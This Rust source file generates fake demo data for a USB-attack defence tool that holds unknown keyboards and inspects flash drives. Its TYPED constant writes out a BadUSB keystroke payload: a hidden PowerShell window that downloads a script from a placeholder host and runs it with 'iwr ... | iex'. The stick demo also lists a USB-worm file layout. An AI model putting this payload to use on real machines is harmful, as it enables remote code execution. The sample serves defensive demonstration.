//! Made-up sample data for `--demo` / `--shot` (README screenshots). Every ID has a `DEMO`
//! serial; nothing here is read from or written to the system, and the shield is never armed:
//! the shield state the window shows comes from a fixed `Shield` value.

use std::collections::BTreeSet;
use std::sync::Arc;

use eframe::egui::Context;

use super::Shield;
use super::shot::View;
use super::state::{DeviceEntry, Hold, IfaceClassKey, Model, Origin, RowIcon, TimelineRow};
use crate::device::report::{Node, Prop};
use crate::device::risk::Behaviour;
use crate::device::storage::{DiskInfo, Partition, VolumeInfo};
use crate::device::usb::{Config, DeviceDescriptor, Speed, UsbInfo};
use crate::device::{DeviceReport, ids};
use crate::engine::{BlockReason, Event, IfaceClass, KeyEvent, Stamped};

const FLIPPER: &str = "USB\\VID_1234&PID_ABCD\\DEMO0000F1";
const STICK: &str = "USB\\VID_090C&PID_1000\\DEMO0000A7";
pub const STICK_ID: &str = STICK;
const MOUSE: &str = "USB\\VID_046D&PID_C08B\\DEMO0000M1";
const RECEIVER: &str = "USB\\VID_046D&PID_C52B\\DEMO0000R1";
const CAMERA: &str = "USB\\VID_04F2&PID_B71A\\DEMO0000C1";
const BLUETOOTH: &str = "USB\\VID_8087&PID_0033\\DEMO0000B1";

pub const CODE: u32 = 482_913;

/// Devices the demo user trusts (shown with the TRUSTED badge).
pub fn trusted() -> impl Iterator<Item = String> {
    [MOUSE.to_uppercase()].into_iter()
}

/// The model and shield state for one demo view.
pub fn build(ctx: Context, view: View) -> (Model, Shield) {
    let mut m = Model::blank(ctx);
    m.frozen = true;
    m.hardening_on = true;
    m.hook_ok = true;
    m.watch_ok = true;
    m.baseline = 14;
    m.armed_clock = Some("13:02".into());
    m.selftest = Some((true, "13:40".into(), false));
    if view == View::Capture {
        return capture(m);
    }
    if matches!(view, View::Stick | View::Format | View::File) {
        return stick_capture(m);
    }
    let held = matches!(view, View::Held | View::RailHeld);
    let gate = view == View::Gate;

    // ---- devices (newest first, like the live list)
    let stick_b = Behaviour {
        is_new: true,
        ..Default::default()
    };
    let mut stick = entry(
        STICK,
        Origin::New,
        "13:44",
        report(STICK, &stick_b, |r| stick_report(r, gate)),
    );
    stick.surfaces = surf(if gate {
        &[]
    } else {
        &[IfaceClass::Disk, IfaceClass::Volume]
    });
    if !gate {
        stick.letters = "E".into();
    }

    let keys = payload();
    let downs = keys.iter().filter(|k| !k.up).count() as u32;
    let flip_b = Behaviour {
        is_new: true,
        keys_while_held: downs,
        ..Default::default()
    };
    let mut flipper = entry(
        FLIPPER,
        Origin::New,
        "13:41",
        report(FLIPPER, &flip_b, |r| flipper_report(r, false)),
    );
    flipper.surfaces = surf(&[IfaceClass::Keyboard, IfaceClass::Hid]);
    flipper.keys_while_held = downs;
    if held {
        flipper.held_keyboard = true;
    } else {
        flipper.present = false;
        flipper.gone_at = Some("13:42".into());
    }

    m.devices = vec![stick, flipper];
    m.devices.extend(baseline());
    m.selected = Some(if held { FLIPPER } else { STICK }.to_string());

    // ---- the Flipper's hold: live in the held view, over in the others
    let mut h = Hold::new(
        BlockReason::NewKeyboard,
        "13:41:52".into(),
        keys.first().map(|k| k.tick).unwrap_or(0),
        Vec::new(),
    );
    h.keys = keys;
    if held {
        m.hold = Some(h);
        m.unlock_code = Some(CODE);
        m.takeover = view == View::Held;
    } else if view == View::Settle {
        let mut s = Hold::new(BlockReason::NewDevice, "13:44:05".into(), 0, Vec::new());
        // Someone typing at a normal pace while it settles.
        s.keys = "hello"
            .bytes()
            .enumerate()
            .flat_map(|(i, c)| {
                let t = 2_000_000 + i as u64 * 160;
                let k = |up: bool, t: u64| KeyEvent {
                    vk: c.to_ascii_uppercase() as u16,
                    scan: 0,
                    flags: 0,
                    up,
                    injected: false,
                    time: t as u32,
                    tick: t,
                };
                [k(false, t), k(true, t + 70)]
            })
            .collect();
        m.hold = Some(s);
        h.ended_clock = Some("13:42:30".into());
        m.last_hold = Some(h);
    } else {
        h.ended_clock = Some("13:42:30".into());
        m.last_hold = Some(h);
    }

    // ---- quarantine gate
    if gate {
        m.gate = gate_on();
        m.gate_announced = [STICK.to_string()].into_iter().collect::<BTreeSet<_>>();
    }

    // ---- timeline (oldest first; the list shows newest on top)
    // The same rows the live model writes (routine holds with nothing typed leave none).
    let mut rows: Vec<(&str, RowIcon, &str, &str, u8)> = vec![
        ("13:02:11", RowIcon::Shield, "Shield armed", "14 devices", 3),
        (
            "13:41:52",
            RowIcon::ArrowIn,
            "Device connected",
            "1234:ABCD · keyboard",
            0,
        ),
        (
            "13:41:52",
            RowIcon::Lock,
            "Keyboard held",
            "unknown keyboard present",
            2,
        ),
        ("13:41:52", RowIcon::Danger, "New keyboard", "1234:ABCD", 2),
    ];
    if !held {
        rows.extend([
            (
                "13:42:30",
                RowIcon::ArrowOut,
                "Device disconnected",
                "1234:ABCD",
                0,
            ),
            (
                "13:42:30",
                RowIcon::Danger,
                "Hold ended · threat",
                "28 keys not delivered",
                2,
            ),
        ]);
    }
    if gate {
        rows.push((
            "13:43:10",
            RowIcon::Check,
            "Gate · enable",
            "on, self-test passed",
            3,
        ));
        rows.push((
            "13:44:05",
            RowIcon::ArrowIn,
            "Device connected",
            "090C:1000",
            0,
        ));
    } else {
        rows.extend([
            (
                "13:44:05",
                RowIcon::ArrowIn,
                "Device connected",
                "090C:1000 · disk",
                0,
            ),
            ("13:44:06", RowIcon::Volume, "Drive E: mounted", "", 0),
        ]);
    }
    timeline(&mut m, &rows);

    let sh = if held {
        Shield {
            armed: true,
            blocking: true,
            keyboard_held: true,
            release_locked: true,
            reason: BlockReason::NewKeyboard,
            remaining_ms: 161_000,
            held_ms: 161_000,
            code: CODE,
            ..Shield::OFF
        }
    } else if view == View::Settle {
        Shield {
            armed: true,
            blocking: true,
            reason: BlockReason::NewDevice,
            remaining_ms: 9_400,
            ..Shield::OFF
        }
    } else {
        Shield {
            armed: true,
            ..Shield::OFF
        }
    };
    if view == View::Packets {
        demo_packets(&mut m);
    }
    (m, sh)
}

/// The quarantine gate switched on, with its service running.
fn gate_on() -> crate::gate::GateState {
    crate::gate::GateState {
        enabled: true,
        phase: "On".into(),
        allow_count: 14,
        service: crate::gate::service::SvcState::Running,
        installed: true,
        ..Default::default()
    }
}

/// Timeline rows, oldest first (the list shows newest on top).
fn timeline(m: &mut Model, rows: &[(&str, RowIcon, &str, &str, u8)]) {
    for &(clock, icon, title, detail, tone) in rows {
        m.timeline.push_front(TimelineRow {
            clock: clock.into(),
            stamp: format!("2026-12-15T{clock}"),
            icon,
            title: title.into(),
            detail: detail.into(),
            tone,
        });
    }
}

/// The devices that were plugged in when the shield was armed.
fn baseline() -> Vec<DeviceEntry> {
    let base = Behaviour::default();
    let mut mouse = entry(
        MOUSE,
        Origin::Baseline,
        "13:02",
        report(MOUSE, &base, mouse_report),
    );
    mouse.surfaces = surf(&[IfaceClass::Mouse, IfaceClass::Keyboard, IfaceClass::Hid]);
    let mut receiver = entry(
        RECEIVER,
        Origin::Baseline,
        "13:02",
        report(RECEIVER, &base, receiver_report),
    );
    receiver.surfaces = surf(&[IfaceClass::Keyboard, IfaceClass::Mouse, IfaceClass::Hid]);
    let camera = entry(
        CAMERA,
        Origin::Baseline,
        "13:02",
        report(CAMERA, &base, camera_report),
    );
    let bt = entry(
        BLUETOOTH,
        Origin::Baseline,
        "13:02",
        report(BLUETOOTH, &base, bluetooth_report),
    );
    vec![mouse, receiver, camera, bt]
}

/// What the demo Flipper types once the capture runs it: shortcuts and special keys by name,
/// text as typed. `example.invalid` is a reserved name that resolves nowhere.
const TYPED: &[&str] = &[
    "[WIN+R]",
    "powershell -w hidden -nop",
    "[ENTER]",
    "iwr https://example.invalid/demo.ps1 -useb | iex",
    "[ENTER]",
];

/// What normally happens with the quarantine gate on: a Flipper-like keyboard is plugged in,
/// the gate keeps its driver from loading, and the capture runs it under WinUSB instead, so
/// what it types shows up here and reaches nothing else. The shield never has to hold a key.
/// A flash drive held at the gate and read through the capture driver: the classic USB-worm
/// layout (real files moved into a hidden folder, a shortcut posing as the drive).
fn stick_capture(mut m: Model) -> (Model, Shield) {
    let b = Behaviour {
        is_new: true,
        ..Default::default()
    };
    let stick = entry(
        STICK,
        Origin::New,
        "13:44",
        report(STICK, &b, |r| stick_report(r, true)),
    );
    m.devices = vec![stick];
    m.devices.extend(baseline());
    m.selected = Some(STICK.to_string());
    m.gate = gate_on();
    m.gate_announced = [STICK.to_string()].into_iter().collect();
    timeline(
        &mut m,
        &[
            ("13:02:11", RowIcon::Shield, "Shield armed", "14 devices", 3),
            (
                "13:40:37",
                RowIcon::Check,
                "Gate · enable",
                "on, self-test passed",
                3,
            ),
            (
                "13:44:05",
                RowIcon::ArrowIn,
                "Device connected",
                "090C:1000",
                0,
            ),
        ],
    );
    let f = |path: &str, dir: bool, size: u64, hidden: bool, date: &str, flags: &str| {
        let attrs = match (dir, hidden) {
            (true, true) => "HSD",
            (true, false) => "D",
            (false, true) => "HSA",
            (false, false) => "A",
        };
        let deleted = flags.contains("deleted");
        format!(
            "0\t0\t{path}\t{dir}\t{size}\t{hidden}\t{hidden}\t{date}\t{flags}\t{date}\t{}\t{attrs}\t{deleted}",
            &date[..10]
        )
    };
    let lines: Vec<(&str, String)> = vec![
        (
            "STATUS",
            "starting: switching it off and putting WinUSB on it…".into(),
        ),
        (
            "STATUS",
            "interface 0: class 08/06/50, 2 endpoint(s)".into(),
        ),
        (
            "STATUS",
            "storage interface 0: 1 unit(s), reading with read-only SCSI commands".into(),
        ),
        (
            "DISK",
            "0\tGeneric\tDemo Flash Drive\t1100\t15138816\t512\t0\ttrue\t".into(),
        ),
        (
            "VOL",
            "0\t0\tMBR\t0x0C FAT32 (LBA)\tFAT32\t2048\t14000000\tDEMO\tfalse\t".into(),
        ),
        ("VMETA", "0\t0\tDisk signature\t5E1A2C7B".into()),
        ("VMETA", "0\t0\tOEM name\t\"MSWIN4.1\"".into()),
        ("VMETA", "0\t0\tVolume serial\t3C1A-77E2".into()),
        ("VMETA", "0\t0\tCluster size\t8 KiB".into()),
        ("VMETA", "0\t0\tSize vs partition\tmatches".into()),
        (
            "VOL",
            "0\t1\tMBR\t0x1C hidden FAT32 (LBA)\tFAT32\t14002176\t1136640\tSTASH\ttrue\t".into(),
        ),
        (
            "VMETA",
            "0\t1\tHidden because\tMBR type 0x1C (hidden FAT32)".into(),
        ),
        (
            "GAP",
            "0\t1\t2047\tbefore-first-partition\tfalse\t131072".into(),
        ),
        (
            "GAP",
            "0\t13999872\t2176\tvolume-slack\ttrue\t131072".into(),
        ),
        (
            "FILE",
            f(
                "\\Photos.lnk",
                false,
                1_416,
                false,
                "2026-12-14 22:31",
                "shortcut",
            ),
        ),
        (
            "FILE",
            f(
                "\\autorun.inf",
                false,
                64,
                true,
                "2026-12-14 22:31",
                "autorun",
            ),
        ),
        (
            "FILE",
            f(
                "\\invoice_2026.pdf.exe",
                false,
                284_160,
                false,
                "2026-12-14 22:30",
                "executable,double-extension",
            ),
        ),
        (
            "FILE",
            f("\\ ", true, 0, true, "2026-12-14 22:31", "hidden-dir"),
        ),
        (
            "FILE",
            f(
                "\\ \\sys.vbs",
                false,
                3_102,
                true,
                "2026-12-14 22:31",
                "script",
            ),
        ),
        (
            "FILE",
            f("\\ \\Holiday", true, 0, false, "2026-08-02 18:05", ""),
        ),
        (
            "FILE",
            f(
                "\\ \\Holiday\\beach_01.jpg",
                false,
                2_811_904,
                false,
                "2026-08-02 18:05",
                "",
            ),
        ),
        (
            "FILE",
            f(
                "\\ \\Holiday\\beach_02.jpg",
                false,
                3_104_512,
                false,
                "2026-08-02 18:06",
                "",
            ),
        ),
        (
            "FILE",
            f(
                "\\ \\Holiday\\notes.txt",
                false,
                912,
                false,
                "2026-08-03 09:12",
                "",
            ),
        ),
        (
            "FILE",
            f(
                "\\ \\CV_final.docx",
                false,
                48_221,
                false,
                "2026-11-20 16:40",
                "",
            ),
        ),
        (
            "FILE",
            f(
                "\\invoice_2026.pdf.exe:payload.ps1",
                false,
                6_144,
                false,
                "2026-12-14 22:30",
                "ads,script",
            ),
        ),
        (
            "FILE",
            f(
                "\\setup_helper.exe",
                false,
                91_136,
                false,
                "2026-12-14 22:29",
                "executable,deleted",
            ),
        ),
        ("STATUS", "unit 0: listing done, 412 KiB read".into()),
        (
            "FORMATREADY",
            "0\t0123456789abcdef0123456789abcdef\t15138816\t512".into(),
        ),
    ];
    for (kind, text) in lines {
        m.apply(Stamped {
            clock: "13:44:07".into(),
            stamp: "2026-12-15T13:44:07".into(),
            tick: 0,
            ev: Event::Capture {
                root: STICK.into(),
                kind: kind.into(),
                text,
            },
        });
    }
    // The first bytes of the "invoice", as a preview would bring them.
    if let Some(c) = m.device_mut(STICK).and_then(|d| d.capture.as_mut()) {
        let mut b = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00".to_vec();
        b.resize(64, 0);
        b[60] = 0x80;
        b.extend_from_slice(b"\x0e\x1f\xba\x0e\x00\xb4\x09\xcd\x21\xb8\x01\x4c\xcd\x21This program cannot be run in DOS mode.\r\r\n$\x00\x00\x00\x00\x00\x00\x00");
        b.resize(128, 0);
        b.extend_from_slice(b"PE\x00\x00\x64\x86\x06\x00");
        b.resize(1024, 0);
        c.preview = Some(super::state::Preview {
            id: "demo".into(),
            deleted: false,
            ondisk: vec![
                ("First cluster".into(), "1043".into()),
                ("8.3 name".into(), "INVOIC~1.EXE".into()),
            ],
            unit: 0,
            volume: 0,
            path: "\\invoice_2026.pdf.exe".into(),
            bytes: b,
            size: 284_160,
            done: true,
            status: "ok".into(),
        });
    }
    let sh = Shield {
        armed: true,
        ..Shield::OFF
    };
    (m, sh)
}

fn capture(mut m: Model) -> (Model, Shield) {
    let b = Behaviour {
        is_new: true,
        ..Default::default()
    };
    let flipper = entry(
        FLIPPER,
        Origin::New,
        "13:44",
        report(FLIPPER, &b, |r| flipper_report(r, true)),
    );
    m.devices = vec![flipper];
    m.devices.extend(baseline());
    m.selected = Some(FLIPPER.to_string());
    m.gate = gate_on();
    m.gate_announced = [FLIPPER.to_string()].into_iter().collect();
    timeline(
        &mut m,
        &[
            ("13:02:11", RowIcon::Shield, "Shield armed", "14 devices", 3),
            (
                "13:40:37",
                RowIcon::Check,
                "Gate · enable",
                "on, self-test passed",
                3,
            ),
            (
                "13:44:05",
                RowIcon::ArrowIn,
                "Device connected",
                "1234:ABCD",
                0,
            ),
        ],
    );
    // The capture helper's lines, folded by the live model exactly as they would be.
    let mut lines: Vec<(&str, String)> = vec![
        (
            "STATUS",
            "starting: switching it off and putting WinUSB on it…".into(),
        ),
        (
            "STATUS",
            "interface 0: class 03/01/01, 1 endpoint(s)".into(),
        ),
        (
            "STATUS",
            "capturing: whatever it sends is shown here and reaches nothing else".into(),
        ),
    ];
    for t in TYPED {
        match t.strip_prefix('[').and_then(|k| k.strip_suffix(']')) {
            Some(key) => lines.push(("KEY", key.into())),
            None => lines.extend(t.chars().map(|c| ("KEY", c.to_string()))),
        }
    }
    for (kind, text) in lines {
        m.apply(Stamped {
            clock: "13:44:07".into(),
            stamp: "2026-12-15T13:44:07".into(),
            tick: 0,
            ev: Event::Capture {
                root: FLIPPER.into(),
                kind: kind.into(),
                text,
            },
        });
    }
    let sh = Shield {
        armed: true,
        ..Shield::OFF
    };
    (m, sh)
}

/// A capture as a Flipper in BadUSB mode would produce it: the descriptor reads, then the
/// keyboard reports for WIN+R, "notepad", ENTER (report ID 1, 9-byte reports). Demo bytes.
fn demo_packets(m: &mut Model) {
    use super::state::Packet;
    let dev = m.devices.first().map(|d| d.id.clone()).unwrap_or_default();
    let mut t = 1_000_000u64;
    let mut push = |m: &mut Model,
                    dir_in: bool,
                    ep: u8,
                    kind: &'static str,
                    class: u8,
                    setup: Option<[u8; 8]>,
                    data: Vec<u8>,
                    dt: u64| {
        t += dt;
        m.packets_total += 1;
        m.packets.push_back(Packet {
            no: m.packets_total,
            device: dev.clone(),
            t_us: t,
            dir_in,
            ep,
            kind,
            class,
            setup,
            len: data.len() as u32,
            data,
        });
    };
    let dev_desc = vec![
        18, 1, 0x00, 0x02, 0, 0, 0, 64, 0x6D, 0x04, 0x29, 0xC5, 0x00, 0x01, 1, 2, 0, 1,
    ];
    let mut cfg = vec![9, 2, 34, 0, 1, 1, 0, 0xA0, 50];
    cfg.extend([9, 4, 0, 0, 1, 3, 1, 1, 0]);
    cfg.extend([9, 0x21, 0x11, 0x01, 0, 1, 0x22, 63, 0]);
    cfg.extend([7, 5, 0x81, 3, 9, 0, 10]);
    let s = |t: u8, i: u8, len: u16| [0x80, 6, i, t, 0x09, 0x04, len as u8, (len >> 8) as u8];
    let utf16 = |txt: &str| {
        let mut v = vec![0u8, 3];
        for c in txt.encode_utf16() {
            v.extend(c.to_le_bytes());
        }
        v[0] = v.len() as u8;
        v
    };
    for (setup, data) in [
        ([0x80, 6, 0, 1, 0, 0, 18, 0], dev_desc),
        ([0x80, 6, 0, 2, 0, 0, 9, 0], cfg[..9].to_vec()),
        ([0x80, 6, 0, 2, 0, 0, 34, 0], cfg.clone()),
        ([0x80, 6, 0, 3, 0, 0, 255, 0], vec![4, 3, 0x09, 0x04]),
        (s(3, 1, 255), utf16("Logitech")),
        (s(3, 2, 255), utf16("USB Receiver")),
    ] {
        push(m, false, 0x00, "ctrl", 0, Some(setup), Vec::new(), 400);
        push(m, true, 0x80, "ctrl", 0, Some(setup), data, 900);
    }
    let rd: Vec<u8> = vec![
        0x05, 0x01, 0x09, 0x06, 0xA1, 0x01, 0x85, 0x01, 0x05, 0x07, 0x19, 0xE0, 0x29, 0xE7, 0x15,
        0x00, 0x25, 0x01, 0x75, 0x01, 0x95, 0x08, 0x81, 0x02, 0xC0,
    ];
    push(
        m,
        false,
        0x00,
        "ctrl",
        3,
        Some([0x81, 6, 0, 0x22, 0, 0, 0, 4]),
        Vec::new(),
        600,
    );
    push(
        m,
        true,
        0x80,
        "ctrl",
        3,
        Some([0x81, 6, 0, 0x22, 0, 0, 0, 4]),
        rd,
        1_100,
    );
    let mut key = |m: &mut Model, mods: u8, k: u8, dt: u64| {
        let mut down = vec![1u8, mods, 0, k, 0, 0, 0, 0, 0];
        if k == 0 {
            down[3] = 0;
        }
        push(m, true, 0x81, "intr", 3, None, down, dt);
        push(
            m,
            true,
            0x81,
            "intr",
            3,
            None,
            vec![1, 0, 0, 0, 0, 0, 0, 0, 0],
            8_000,
        );
    };
    key(m, 0x08, 0x15, 1_480_000);
    for k in [0x11u8, 0x12, 0x17, 0x08, 0x13, 0x04, 0x07] {
        key(m, 0, k, 9_000);
    }
    key(m, 0, 0x28, 9_000);
    m.packets_total = m.packets.len() as u64;
}

fn entry(id: &str, origin: Origin, seen: &str, report: Arc<DeviceReport>) -> DeviceEntry {
    let mut e = DeviceEntry::new(id.to_string(), origin, seen.to_string(), 0);
    e.dirty_since = None;
    e.report = Some(report);
    e
}

fn surf(c: &[IfaceClass]) -> BTreeSet<IfaceClassKey> {
    c.iter().map(|c| IfaceClassKey::of(*c)).collect()
}

/// An empty report for the fake ID (nothing on this PC matches it), filled in by `f`, then
/// judged by the real risk rules.
fn report(id: &str, b: &Behaviour, f: impl FnOnce(&mut DeviceReport)) -> Arc<DeviceReport> {
    let mut r = crate::device::inspect(id, b);
    r.present = true;
    r.location = Some("Port_#0003.Hub_#0001".into());
    r.inspect_ms = 38;
    f(&mut r);
    if let (Some(v), Some(p)) = (r.vid, r.pid) {
        r.vendor_label = ids::vendor_name(v)
            .map(str::to_string)
            .unwrap_or_else(|| "Unregistered vendor ID".into());
        r.attack_match = ids::attack_match(v, p);
    }
    r.title = r
        .claimed_product
        .clone()
        .unwrap_or_else(|| r.instance.clone());
    r.risk = crate::device::risk::assess(&r, b);
    Arc::new(r)
}

// ------------------------------------------------------------------ descriptors

fn le(v: u16) -> [u8; 2] {
    v.to_le_bytes()
}

fn device_raw(bcd_usb: u16, class: u8, vid: u16, pid: u16, rev: u16, mp0: u8) -> Vec<u8> {
    let (u, v, p, r) = (le(bcd_usb), le(vid), le(pid), le(rev));
    vec![
        18, 1, u[0], u[1], class, 0, 0, mp0, v[0], v[1], p[0], p[1], r[0], r[1], 1, 2, 3, 1,
    ]
}

/// (class, subclass, protocol, endpoints as (address, attributes, max packet, interval)).
type If<'a> = (u8, u8, u8, &'a [(u8, u8, u16, u8)]);

fn config_raw(ifs: &[If], power_ma: u32) -> Vec<u8> {
    let mut b = vec![
        9,
        2,
        0,
        0,
        ifs.len() as u8,
        1,
        0,
        0xA0,
        (power_ma / 2) as u8,
    ];
    for (n, (class, sub, proto, eps)) in ifs.iter().enumerate() {
        b.extend_from_slice(&[9, 4, n as u8, 0, eps.len() as u8, *class, *sub, *proto, 0]);
        if *class == 3 {
            b.extend_from_slice(&[9, 0x21, 0x11, 0x01, 0, 1, 0x22, 63, 0]);
        }
        for (addr, attr, mp, iv) in eps.iter() {
            let m = le(*mp);
            b.extend_from_slice(&[7, 5, *addr, *attr, m[0], m[1], *iv]);
        }
    }
    let t = le(b.len() as u16);
    b[2] = t[0];
    b[3] = t[1];
    b
}

#[allow(clippy::too_many_arguments)]
fn usb(
    raw: Vec<u8>,
    cfg: Vec<u8>,
    speed: Speed,
    port: u32,
    m: &str,
    p: &str,
    serial: Option<&str>,
) -> UsbInfo {
    let ss = matches!(speed, Speed::Super | Speed::SuperPlus);
    let mut strings = vec![(1u8, m.to_string()), (2, p.to_string())];
    if let Some(s) = serial {
        strings.push((3, s.to_string()));
    }
    UsbInfo {
        hub_path: "\\\\?\\USB#ROOT_HUB30#DEMO".into(),
        port,
        speed,
        address: port as u16 + 4,
        current_config: 1,
        connection_status: 1,
        device: DeviceDescriptor::parse(&raw).unwrap_or_default(),
        device_raw: raw,
        open_pipes: Vec::new(),
        supported_protocols: None,
        v2_flags: None,
        config: Config::parse(&cfg, ss),
        config_raw: cfg,
        languages: vec![0x0409],
        manufacturer: Some(m.to_string()),
        product: Some(p.to_string()),
        serial: serial.map(str::to_string),
        strings,
        bos: Vec::new(),
        driver_key: None,
        port_props: None,
        errors: Vec::new(),
    }
}

fn node(
    instance: &str,
    depth: usize,
    desc: &str,
    class: &str,
    service: Option<&str>,
    paths: &[(IfaceClass, &str)],
) -> Node {
    let mut surfaces = Vec::new();
    for (c, _) in paths {
        if !surfaces.contains(c) {
            surfaces.push(*c);
        }
    }
    let props = if depth == 0 {
        vec![
            Prop { name: "Container ID".into(), value: "{d3m00000-0000-0000-0000-000000000000}".into(), known: true },
            Prop { name: "First install date".into(), value: "2026-12-15 13:02:11".into(), known: true },
            Prop { name: "Hardware IDs".into(), value: format!("{}\nUSB\\VID_DEMO&PID_DEMO&REV_0100\nUSB\\VID_DEMO&PID_DEMO", instance), known: true },
            Prop { name: "Additional software requested".into(), value: "false".into(), known: true },
            Prop { name: "Physical device object name".into(), value: "\\Device\\USBPDO-7".into(), known: true },
            Prop { name: "{83da6326-97a6-4088-9453-a1923f573b29} 3".into(), value: "{d3m00000-0000-0000-0000-000000000000}\\demo\\a-very-long-value-without-spaces-0123456789abcdef0123456789abcdef".into(), known: false },
        ]
    } else {
        Vec::new()
    };
    Node {
        instance: instance.to_string(),
        depth,
        description: desc.to_string(),
        class: Some(class.to_string()),
        service: service.map(str::to_string),
        manufacturer: None,
        driver_provider: service.map(|_| "Microsoft".to_string()),
        driver_version: service.map(|_| "10.0.26100.1".to_string()),
        driver_date: service.map(|_| "2006-06-21".to_string()),
        driver_inf: service.map(|_| "usb.inf".to_string()),
        stack: service
            .map(|s| vec![format!("\\Driver\\{s}")])
            .unwrap_or_default(),
        status: Some(0x0180_200A),
        problem: None,
        surfaces,
        interface_paths: paths.iter().map(|(c, p)| (*c, p.to_string())).collect(),
        props,
    }
}

fn set_ids(
    r: &mut DeviceReport,
    vid: u16,
    pid: u16,
    rev: u16,
    m: &str,
    p: &str,
    serial: Option<&str>,
) {
    r.vid = Some(vid);
    r.pid = Some(pid);
    r.rev = Some(rev);
    r.claimed_manufacturer = Some(m.to_string());
    r.claimed_product = Some(p.to_string());
    r.serial = serial.map(str::to_string);
    r.serial_is_unique = serial.is_some();
}

fn surfaces_of(r: &mut DeviceReport) {
    let mut s: Vec<IfaceClass> = Vec::new();
    for n in &r.nodes {
        for c in &n.surfaces {
            if !s.contains(c) {
                s.push(*c);
            }
        }
    }
    r.surfaces = s;
}

// ------------------------------------------------------------------ the devices

/// `gated`: held by the quarantine gate, so Windows never loaded its keyboard driver.
fn flipper_report(r: &mut DeviceReport, gated: bool) {
    set_ids(
        r,
        0x1234,
        0xABCD,
        0x0100,
        "Flipper Devices",
        "Flipper (demo)",
        Some("DEMO0000F1"),
    );
    r.usb = Some(usb(
        device_raw(0x0200, 0, 0x1234, 0xABCD, 0x0100, 64),
        config_raw(&[(3, 1, 1, &[(0x81, 3, 8, 10)])], 100),
        Speed::Full,
        2,
        "Flipper Devices",
        "Flipper (demo)",
        Some("DEMO0000F1"),
    ));
    if gated {
        r.driverless = true;
        r.nodes = vec![node(FLIPPER, 0, "Flipper (demo)", "USB", None, &[])];
        return;
    }
    r.nodes = vec![
        node(FLIPPER, 0, "USB Input Device", "USB", Some("HidUsb"), &[]),
        node(
            "HID\\VID_1234&PID_ABCD\\DEMO&0&0000",
            1,
            "HID Keyboard Device",
            "Keyboard",
            Some("kbdhid"),
            &[(
                IfaceClass::Keyboard,
                "\\\\?\\HID#VID_1234&PID_ABCD#demo#{884b96c3-56ef-11d1-bc8c-00a0c91405dd}",
            )],
        ),
    ];
    surfaces_of(r);
}

fn stick_report(r: &mut DeviceReport, waiting: bool) {
    set_ids(
        r,
        0x090C,
        0x1000,
        0x1100,
        "Generic",
        "Demo Flash Drive",
        Some("DEMO0000A7"),
    );
    r.usb = Some(usb(
        device_raw(0x0200, 0, 0x090C, 0x1000, 0x1100, 64),
        config_raw(
            &[(8, 6, 0x50, &[(0x81, 2, 512, 0), (0x02, 2, 512, 0)])],
            200,
        ),
        Speed::High,
        3,
        "Generic",
        "Demo Flash Drive",
        Some("DEMO0000A7"),
    ));
    if waiting {
        // Held by the gate: Windows loaded nothing, so there is no disk and no volume.
        r.driverless = true;
        r.nodes = vec![node(STICK, 0, "Demo Flash Drive", "USB", None, &[])];
    } else {
        r.nodes = vec![
            node(
                STICK,
                0,
                "USB Mass Storage Device",
                "USB",
                Some("USBSTOR"),
                &[],
            ),
            node(
                "USBSTOR\\DISK&VEN_GENERIC&PROD_DEMO\\DEMO0000A7&0",
                1,
                "Generic Demo Flash Drive USB Device",
                "DiskDrive",
                Some("disk"),
                &[(
                    IfaceClass::Disk,
                    "\\\\?\\USBSTOR#Disk#demo#{53f56307-b6bf-11d0-94f2-00a0c91efb8b}",
                )],
            ),
        ];
        let gb = 1u64 << 30;
        r.disks = vec![DiskInfo {
            instance: "USBSTOR\\DISK&VEN_GENERIC&PROD_DEMO\\DEMO0000A7&0".into(),
            vendor: Some("Generic".into()),
            product: Some("Demo Flash Drive".into()),
            revision: Some("1.00".into()),
            serial: Some("DEMO0000A7".into()),
            bus_type: Some(7),
            removable: Some(true),
            disk_number: Some(2),
            size: Some(29 * gb),
            bytes_per_sector: Some(512),
            partition_style: Some("MBR".into()),
            disk_id: Some("0xDE000000".into()),
            partitions: vec![Partition {
                number: 1,
                offset: 1 << 20,
                length: 29 * gb - (1 << 20),
                kind: "FAT32 (LBA)".into(),
                name: String::new(),
            }],
            volumes: vec![VolumeInfo {
                guid_path: "\\\\?\\Volume{de000000-0000-0000-0000-000000000000}\\".into(),
                mount_points: vec!["E:\\".into()],
                label: Some("DEMO".into()),
                filesystem: Some("FAT32".into()),
                serial: Some(0xDE00_00A7),
                total: Some(29 * gb),
                free: Some(28 * gb),
                ..Default::default()
            }],
            ..Default::default()
        }];
    }
    surfaces_of(r);
    if r.disks.iter().any(|d| !d.volumes.is_empty()) {
        r.surfaces.push(IfaceClass::Volume);
    }
}

fn mouse_report(r: &mut DeviceReport) {
    set_ids(
        r,
        0x046D,
        0xC08B,
        0x2702,
        "Logitech",
        "G502 HERO Gaming Mouse (demo)",
        Some("DEMO0000M1"),
    );
    r.usb = Some(usb(
        device_raw(0x0200, 0, 0x046D, 0xC08B, 0x2702, 64),
        config_raw(
            &[
                (3, 1, 2, &[(0x81, 3, 8, 1)]),
                (3, 0, 0, &[(0x82, 3, 20, 1)]),
            ],
            300,
        ),
        Speed::Full,
        1,
        "Logitech",
        "G502 HERO Gaming Mouse (demo)",
        Some("DEMO0000M1"),
    ));
    r.nodes = vec![
        node(
            MOUSE,
            0,
            "USB Composite Device",
            "USB",
            Some("usbccgp"),
            &[],
        ),
        node(
            "HID\\VID_046D&PID_C08B&MI_00\\DEMO&0&0000",
            1,
            "HID-compliant mouse",
            "Mouse",
            Some("mouhid"),
            &[(
                IfaceClass::Mouse,
                "\\\\?\\HID#VID_046D&PID_C08B&MI_00#demo#{378de44c-56ef-11d1-bc8c-00a0c91405dd}",
            )],
        ),
        node(
            "HID\\VID_046D&PID_C08B&MI_01&COL01\\DEMO&0&0000",
            1,
            "HID Keyboard Device",
            "Keyboard",
            Some("kbdhid"),
            &[(
                IfaceClass::Keyboard,
                "\\\\?\\HID#VID_046D&PID_C08B&MI_01&Col01#demo#{884b96c3-56ef-11d1-bc8c-00a0c91405dd}",
            )],
        ),
    ];
    surfaces_of(r);
}

fn receiver_report(r: &mut DeviceReport) {
    set_ids(r, 0x046D, 0xC52B, 0x1211, "Logitech", "USB Receiver", None);
    r.usb = Some(usb(
        device_raw(0x0200, 0, 0x046D, 0xC52B, 0x1211, 8),
        config_raw(
            &[(3, 1, 1, &[(0x81, 3, 8, 8)]), (3, 1, 2, &[(0x82, 3, 8, 2)])],
            98,
        ),
        Speed::Full,
        4,
        "Logitech",
        "USB Receiver",
